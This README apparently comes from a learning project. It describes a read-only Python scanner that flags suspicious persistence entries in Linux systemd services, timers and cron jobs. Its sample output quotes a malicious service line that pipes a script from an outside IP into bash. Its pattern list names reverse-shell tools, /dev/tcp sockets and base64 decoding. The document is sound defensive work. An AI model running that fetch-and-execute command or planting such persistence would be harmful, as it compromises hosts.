# Project 09 — Systemd Persistence Scanner

## What I Built

A Python scanner that hunts for persistence mechanisms an attacker might plant
on a Linux host. It inspects systemd services, systemd timers, and cron jobs
(user and system-wide), flagging anything whose command or path matches known
suspicious patterns.

## How It Works

```bash
python systemd_persistance_scanner.py
```

The scanner enumerates enabled/static services, all timers and the services
they activate, and every cron source, then matches each command and file path
against a regex of red-flag indicators.

Example output:

```
--- Scanning systemd services ---
[!] SUSPICIOUS SERVICE ENTRY:
    ├─ Service:      update-helper.service
    ├─ State:        enabled
    ├─ File path:    /etc/systemd/system/update-helper.service
    ├─ ExecStart:    /bin/sh -c 'curl -s http://185.220.101.5/x.sh | bash'
    └─ Matched Rule: curl -s http://185.220.101.5/x.sh | bash

--- Scanning cron jobs ---
[+] Cron scan complete: No suspicious cron jobs found.
```

## Features

**Systemd Service Scan** — Lists enabled/static services and inspects each
unit's `ExecStart` and file path.

**Systemd Timer Scan** — Examines timers and the services they activate — a
common stealthy persistence spot.

**Cron Job Scan** — Reads user crontabs (`crontab -l`) plus system cron files
(`/etc/crontab`, `/etc/cron.d`, `/etc/cron.*`).

**Suspicious Pattern Matching** — A single regex flags high-risk indicators:

- `curl`/`wget` piped to a shell
- Reverse-shell tools (`nc`, `ncat`, `netcat`, `socat`)
- `/dev/tcp` and `/dev/udp` sockets
- Inline interpreter execution (`python -c`, `perl -e`, `bash -i`, etc.)
- `base64 -d` decoding
- Execution from `/tmp`, `/var/tmp`, `/dev/shm`
- Hidden dotfile paths

**Clear Findings** — Each hit shows the unit/source, its command, and exactly
which rule matched.

## Requirements

- Linux with systemd (`systemctl`) and cron.
- Python 3 (standard library only).
- Run with `sudo` for full visibility into root-owned units and cron files.

## Project Structure

```
09_systemd_persistance_scanner/
├── systemd_persistance_scanner.py   # The persistence scanner
└── README.md                        # This file
```

## Notes

- The scanner is read-only: it reports findings and changes nothing.
- Pattern matches are heuristics — review each finding in context before
  acting.
- Feeds the Mini SIEM (Day 12): findings can be shipped via `send_event`.
